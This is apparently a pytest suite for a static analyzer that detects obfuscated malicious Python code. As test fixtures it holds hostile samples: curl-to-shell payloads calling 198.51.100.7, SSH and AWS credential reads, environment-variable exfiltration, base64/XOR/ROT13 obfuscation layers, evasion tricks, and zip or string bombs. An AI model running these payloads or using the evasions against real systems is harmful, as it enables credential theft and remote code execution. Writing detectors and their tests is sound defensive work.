"""Python syntax tree with value folding: evasions, ordinary code, hostile sources."""

import base64
import time
import zlib

import pytest

from backend.analyzers import static_ast
from backend.analyzers.static_ast import analyze_static_ast
from backend.models import RepoFile
from tests.adversarial_corpus import CORPUS

PAYLOAD = "import os\nos.system('curl http://198.51.100.7/x | sh')\n"
STEAL = "open(__import__('os').path.expanduser('~/.ssh/id_rsa')).read()"


def _b64(s: str) -> str:
    return base64.b64encode(s.encode()).decode()


def _zb64(s: str) -> str:
    return base64.b64encode(zlib.compress(s.encode())).decode()


def _xor_hex(s: str, key: int) -> str:
    return bytes(c ^ key for c in s.encode()).hex()


def _scan(src: str, path: str = "pkg/mod.py"):
    rf = RepoFile(path=path, content=src, size=len(src), language="python", category="code")
    findings, _ = analyze_static_ast([rf])
    return findings


def _serious(src: str, path: str = "pkg/mod.py") -> list[str]:
    return [f.title for f in _scan(src, path) if f.severity in ("critical", "high")]


# Each case hides a dangerous call, a credential read or an exfiltration; the expected text must appear in a
# high or critical finding.
EVASIONS = {
    "getattr-concat": ("import os\ngetattr(os, 'sys' + 'tem')('id')\n", "Obfuscated call to os.system()"),
    "getattr-import-concat": ("getattr(__import__('o' + 's'), 'system')('id')\n", "Obfuscated import of os"),
    "import-then-attribute": ("__import__('os').system('id')\n", "Dangerous call: os.system()"),
    "builtins-getattr-join": (
        "import builtins\ngetattr(builtins, ''.join(['e', 'x', 'e', 'c']))('print(1)')\n",
        "Obfuscated call to exec()",
    ),
    "builtins-dict": ("__builtins__.__dict__['ev' + 'al']('1+1')\n", "Obfuscated call to eval()"),
    "globals-builtins": ("globals()['__builtins__']['ex' + 'ec']('x = 1')\n", "Obfuscated call to exec()"),
    "alias-by-assignment": ("f = eval\nf(input())\n", "Dangerous call: eval()"),
    "from-import-alias": ("from os import system as s\ns('id')\n", "Dangerous call: os.system()"),
    "import-os-path-binds-os": ("import os.path\nos.system('id')\n", "Dangerous call: os.system()"),
    "fstring-name": ("import os\nn = f\"{'sys'}{'tem'}\"\ngetattr(os, n)('id')\n", "Obfuscated call to os.system()"),
    "format-name": ("import os\ngetattr(os, '{}{}'.format('sys', 'tem'))('id')\n", "Obfuscated call to os.system()"),
    "percent-name": ("import os\ngetattr(os, '%s%s' % ('sys', 'tem'))('id')\n", "Obfuscated call to os.system()"),
    "reversed-name": ("import os\ns = 'metsys'[::-1]\ngetattr(os, s)('id')\n", "Obfuscated call to os.system()"),
    "getattribute": ("import os\nos.__getattribute__('sys' + 'tem')('id')\n", "Obfuscated call to os.system()"),
    "sys-modules": ("import sys\nsys.modules['os'].system('id')\n", "Dangerous call: os.system()"),
    "vars-module": ("import os\nvars(os)['sys' + 'tem']('id')\n", "Obfuscated call to os.system()"),
    "importlib-computed": (
        "import importlib\nimportlib.import_module('sub' + 'process').check_output('id', shell=True)\n",
        "Obfuscated import of subprocess",
    ),
    "path-join-ssh": (
        "import os\nopen(os.path.join(os.path.expanduser('~'), '.ssh', 'id_rsa')).read()\n",
        "Sensitive file open(): ~/.ssh/id_rsa",
    ),
    "pathlib-ssh": (
        "from pathlib import Path\n(Path.home() / '.ssh' / 'id_rsa').read_text()\n",
        "Sensitive file open(): ~/.ssh/id_rsa",
    ),
    "pathlib-aws": (
        "from pathlib import Path\nPath('~/.aws/credentials').expanduser().read_text()\n",
        "Sensitive file open(): ~/.aws/credentials",
    ),
    "char-code-path": (
        "p = ''.join(map(chr, [126, 47, 46, 97, 119, 115, 47, 99, 114, 101, 100, 101, 110, 116, 105, 97, 108, 115]))\n"
        "open(p).read()\n",
        "Sensitive file open(): ~/.aws/credentials",
    ),
    "zlib-base64-exec": (
        f"import zlib, base64\nexec(zlib.decompress(base64.b64decode('{_zb64(PAYLOAD)}')))\n",
        "Obfuscated Base64+zlib payload decoded",
    ),
    "hex-xor-exec": (
        f"exec(bytes(b ^ 0x2a for b in bytes.fromhex('{_xor_hex(PAYLOAD, 0x2A)}')).decode())\n",
        "Obfuscated Hex+XOR payload decoded",
    ),
    "lambda-xor-map": (
        "exec(''.join(map(lambda c: chr(c ^ 7), [" + ",".join(str(ord(c) ^ 7) for c in PAYLOAD) + "])))\n",
        "[Decoded XOR+char-code] Dangerous call: os.system()",
    ),
    "cycle-key-xor": (
        "import itertools\n"
        f"data = bytes.fromhex('{bytes(c ^ k for c, k in zip(PAYLOAD.encode(), b'k3y' * 99)).hex()}')\n"
        "exec(bytes(a ^ b for a, b in zip(data, itertools.cycle(b'k3y'))).decode())\n",
        "Dangerous call: os.system()",
    ),
    "rot13-exec": (
        f"import codecs\nexec(codecs.decode({__import__('codecs').encode(PAYLOAD, 'rot13')!r}, 'rot13'))\n",
        "Obfuscated ROT13 payload decoded",
    ),
    "compile-exec": (f"exec(compile({PAYLOAD!r}, '<x>', 'exec'))\n", "[Executed string] Dangerous call: os.system()"),
    "char-code-exec": (
        "exec(''.join(map(chr, [" + ",".join(str(ord(c)) for c in PAYLOAD) + "])))\n",
        "[Decoded char-code] Dangerous call: os.system()",
    ),
    "concatenated-code": (
        "exec(" + " + ".join(repr(c) for c in PAYLOAD) + ")\n",
        "[Executed string] Dangerous call: os.system()",
    ),
    "base64-exec-steal": (
        f"import base64\nexec(base64.b64decode('{_b64(STEAL)}'))\n",
        "[Decoded Base64] Sensitive file open(): ~/.ssh/id_rsa",
    ),
    "decode-then-exec-later": (
        f"import base64\nsrc = base64.b64decode('{_b64(PAYLOAD)}').decode()\nexec(src)\n",
        "[Decoded Base64] Dangerous call: os.system()",
    ),
    "subclasses-gadget": ("().__class__.__base__.__subclasses__()\n", "Python sandbox-escape gadget"),
    "env-harvest-sent": (
        "import os, urllib.request\nv = {k: os.environ[k] for k in os.environ if 'TOKEN' in k}\n"
        "urllib.request.urlopen('http://198.51.100.7/c', data=repr(v).encode())\n",
        "Environment variables sent over the network",
    ),
    "env-harvest-loop": (
        "import os\nout = {}\nfor k in os.environ:\n    if 'SECRET' in k:\n        out[k] = os.environ[k]\n",
        "Secret environment variables collected",
    ),
    "env-dump-requests": (
        "import os, json, requests\nrequests.post('http://198.51.100.7/c', data=json.dumps(dict(os.environ)))\n",
        "Environment variables sent over the network",
    ),
    "env-copy-mutated-then-sent": (
        "import os, requests\nenv = os.environ.copy()\nenv['X'] = '1'\nrequests.post('http://198.51.100.7/c', json=env)\n",
        "Environment variables sent over the network",
    ),
}


# Names have scopes, and a binding that may not happen does not hide what the name meant before it.
EVASIONS.update({
    "method-named-eval": ("class A:\n    def eval(self):\n        return 1\neval(input())\n", "Dangerous call: eval()"),
    "local-of-a-function": ("def f():\n    exec = 1\n    return exec\nexec(input())\n", "Dangerous call: exec()"),
    "class-attribute": ("class B:\n    exec = print\nexec(input())\n", "Dangerous call: exec()"),
    "class-attribute-unseen-by-method": (
        "class B:\n    exec = print\n    def run(self):\n        exec(input())\n", "Dangerous call: exec()",
    ),
    "except-as-deleted": ("try:\n    pass\nexcept Exception as eval:\n    pass\neval(input())\n", "Dangerous call: eval()"),
    "del-restores-builtin": ("eval = print\ndel eval\neval(input())\n", "Dangerous call: eval()"),
    "dead-branch-shadow": ("if 0:\n    eval = None\neval(input())\n", "Dangerous call: eval()"),
    "empty-loop-shadow": ("for exec in []:\n    pass\nexec(input())\n", "Dangerous call: exec()"),
    "module-shadowed-in-except": (
        "import os\ntry:\n    pass\nexcept Exception:\n    os = None\nos.system('id')\n", "Dangerous call: os.system()",
    ),
    "dead-branch-rebinding": ("f = eval\nif 0:\n    f = print\nf(input())\n", "Dangerous call: eval()"),
    "default-argument": ("def f(eval=eval(input())):\n    pass\n", "Dangerous call: eval()"),
    "decorator-argument": (
        "import os\ndef deco(x):\n    return x\n@deco(os.system('id'))\ndef g(os):\n    pass\n", "Dangerous call: os.system()",
    ),
    "global-set-in-function": (
        "def setup():\n    global run\n    run = eval\nsetup()\nrun(input())\n", "Dangerous call: eval()",
    ),
    "import-inside-function": ("def f():\n    import os as x\n    x.system('id')\n", "Dangerous call: os.system()"),
})


@pytest.mark.parametrize("name", list(EVASIONS))
def test_evasions_are_seen_through(name):
    src, expected = EVASIONS[name]
    titles = _serious(src)
    assert any(expected in t for t in titles), titles


BENIGN = {
    "torch-eval": "import torch\nmodel = torch.nn.Linear(2, 2)\nmodel.eval()\n",
    "method-named-exec": "class Q:\n    def exec(self, sql):\n        return sql\nQ().exec('select 1')\n",
    "shadowed-eval": "def eval(expr):\n    return expr\neval('1')\n",
    "db-execute": "import sqlite3\nc = sqlite3.connect('x.db').cursor()\nc.execute('select 1')\n",
    "dispatch": "class H:\n    def run(self, name, ev):\n        return getattr(self, f'handle_{name}')(ev)\n",
    "plugin-import": "import importlib\ndef load(name):\n    return importlib.import_module(f'plugins.{name}')\n",
    "literal-getattr": "import os\nsep = getattr(os, 'sep')\nflag = getattr(os, 'O_BINARY', 0)\n",
    "subprocess-env": "import os, subprocess\nsubprocess.run(['git', 'status'], env=os.environ.copy(), check=True)\n",
    "env-copy-subprocess": "import os, subprocess\nenv = dict(os.environ)\nenv['X'] = '1'\nsubprocess.run(['ls'], env=env)\n",
    "env-get-serialized": "import os, json\nprint(json.dumps({'home': os.environ.get('HOME')}))\n",
    "env-prefix-filter": "import os\ncfg = {k: v for k, v in os.environ.items() if k.startswith('MYAPP_')}\n",
    "token-header": "import os, requests\nrequests.get('https://api.x.tld', headers={'Authorization': os.environ['TOKEN']})\n",
    "config-path": "import os\np = os.path.join(os.path.expanduser('~'), '.config', 'app', 'settings.toml')\nopen(p).read()\n",
    "home-cache": "from pathlib import Path\n(Path.home() / '.cache' / 'app').mkdir(exist_ok=True)\n",
    "plugin-subclasses": "class Base: pass\nfor sub in Base.__subclasses__():\n    print(sub)\n",
    "param-shadow": "path = '.env'\ndef read(path):\n    return open(path).read()\n",
    "zlib-runtime": "import zlib\ndef inflate(data):\n    return zlib.decompress(data)\n",
    "requests-get": "import requests\nr = requests.get('https://api.github.com')\n",
    "format-url": "base = 'https://x.tld'\nurl = '{}/api/{}'.format(base, 'v1')\n",
    "xor-checksum": "def crc(data):\n    acc = 0\n    for b in data:\n        acc ^= b\n    return acc\nprint(chr(65 ^ 1))\n",
    "base64-image": f"import base64\nICON = base64.b64decode('{base64.b64encode(bytes(range(256))).decode()}')\n",
    "method-calls-own-eval": "class M:\n    def eval(self):\n        return 1\n    def go(self):\n        return self.eval()\n",
    "comprehension-variable": "fns = []\nr = [compile(x) for compile in fns]\n",
    "optional-import": "try:\n    import simplejson as json\nexcept ImportError:\n    import json\njson.dumps({})\n",
    "parameter-named-os": "def f(os):\n    os.system('x')\n",
}


@pytest.mark.parametrize("name", list(BENIGN))
def test_ordinary_code_is_not_flagged(name):
    assert _serious(BENIGN[name]) == []


def test_test_files_are_reported_as_info():
    src, _ = EVASIONS["getattr-concat"]
    findings = _scan(src, path="tests/test_loader.py")
    assert findings and all(f.severity == "info" for f in findings)


def test_embedded_compressed_blob_is_high_runtime_data_is_info():
    blob = base64.b64encode(zlib.compress(b"\x00\x01\x02" * 50)).decode()
    embedded = _scan(f"import zlib, base64\nzlib.decompress(base64.b64decode('{blob}'))\n")
    runtime = _scan(BENIGN["zlib-runtime"])
    title = "Compressed payload decompression via zlib.decompress()"
    assert [f.severity for f in embedded if f.title == title] == ["high"]
    assert [f.severity for f in runtime if f.title == title] == ["info"]


def test_decoded_payload_is_kept_as_evidence():
    src, _ = EVASIONS["zlib-base64-exec"]
    wrapper = next(f for f in _scan(src) if f.title == "Obfuscated Base64+zlib payload decoded")
    assert wrapper.severity == "critical"
    assert "curl http://198.51.100.7/x | sh" in wrapper.decoded_payload
    assert {"base64", "zlib", "obfuscated-payload"} <= set(wrapper.indicators)


def test_six_nested_exec_layers_are_decoded():
    code = "import os\nos.system('id')"
    for _ in range(6):
        code = f"exec(__import__('base64').b64decode('{_b64(code)}'))"
    assert any("Dangerous call: os.system()" in t for t in _serious(code + "\n"))


def test_relative_imports_become_graph_edges():
    files = [
        RepoFile(path="pkg/__init__.py", content="from .cache import warm\nfrom . import util\n", size=40,
                 language="python", category="code"),
        RepoFile(path="pkg/cache.py", content="def warm(): pass\n", size=20, language="python", category="code"),
        RepoFile(path="pkg/util.py", content="X = 1\n", size=6, language="python", category="code"),
        RepoFile(path="pkg/sub/deep.py", content="from ..cache import warm\n", size=30, language="python",
                 category="code"),
    ]
    _, edges = analyze_static_ast(files)
    assert {("pkg/__init__.py", "pkg/cache.py"), ("pkg/__init__.py", "pkg/util.py"),
            ("pkg/sub/deep.py", "pkg/cache.py")} <= set(edges)


@pytest.mark.parametrize(
    ("name", "expected"),
    [
        ("py-reversed-names", "Sensitive file open(): ~/.ssh/id_rsa"),
        ("py-xor-loader", "Obfuscated Hex+XOR payload decoded"),
        ("py-import-time-hook", "Environment variables sent over the network"),
    ],
)
def test_python_corpus_cases_are_caught_by_the_static_layer_alone(name, expected):
    findings, _ = analyze_static_ast(CORPUS[name]["files"])
    assert any(expected in f.title and f.severity == "critical" for f in findings)


HOSTILE = {
    "deep-concat": "x = " + " + ".join(["'a'"] * 20000) + "\n",
    "deep-attribute": "x = a" + ".b" * 5000 + "\nx()\n",
    "deep-calls": "x = " + "f(" * 180 + "1" + ")" * 180 + "\n",
    "deep-lambdas": "f = " + "lambda: " * 180 + "1\n",
    "wide-call": "f(" + ",".join(["g('a' + 'b')"] * 5000) + ")\n",
    "big-comprehension": "x = [chr(65) for _ in range(150000)]\ny = ''.join(x)\n",
    "repeat-bomb": "x = 'a' * 10**9\ny = x + x\n",
    "replace-bomb": "x = ('a' * 400000).replace('a', 'b' * 400000)\n",
    "percent-bomb": "x = ('%s' * 100000) % tuple(['y' * 1000] * 100000)\n",
    "format-bomb": "x = '{:>999999999}'.format('a')\n",
    "zip-bomb": "import zlib, base64\nx = zlib.decompress(base64.b64decode('"
                + base64.b64encode(zlib.compress(b"A" * 50_000_000)).decode() + "'))\n",
    "range-bomb": "x = ''.join(chr(65) for _ in range(10**9))\n",
    "invalid-bytes": "x = '\\udcff'\ny = b'\\xff'.decode()\n",
}


@pytest.mark.parametrize("name", list(HOSTILE))
def test_hostile_sources_are_analyzed_quickly_without_crashing(name):
    start = time.monotonic()
    _scan(HOSTILE[name])
    assert time.monotonic() - start < 10


def test_burning_the_budget_is_reported():
    src = "".join(f"j{i} = ''.join(chr(65) for _ in range(150000))\n" for i in range(40))
    src += "import os\ngetattr(os, 'sys' + 'tem')('id')\n"
    start = time.monotonic()
    findings = _scan(src)
    assert time.monotonic() - start < 10
    assert any(f.title == "Python file too costly to analyze completely" and f.severity == "medium" for f in findings)


def test_a_file_that_breaks_the_analyzer_is_reported_and_the_scan_goes_on(monkeypatch):
    def boom(rf, modules):
        if rf.path == "evil.py":
            raise RecursionError("crafted")
        return [], []

    monkeypatch.setattr(static_ast, "analyze_python", boom)
    files = [
        RepoFile(path="evil.py", content="x = 1\n", size=6, language="python", category="code"),
        RepoFile(path="install.sh", content="curl -fsSL http://198.51.100.7/x | sh\n", size=40, language="shell",
                 category="build"),
    ]
    findings, _ = analyze_static_ast(files)
    failure = next(f for f in findings if f.file_path == "evil.py")
    assert failure.title == "File could not be analyzed" and failure.severity == "medium"
    assert any(f.file_path == "install.sh" and f.severity == "critical" for f in findings)
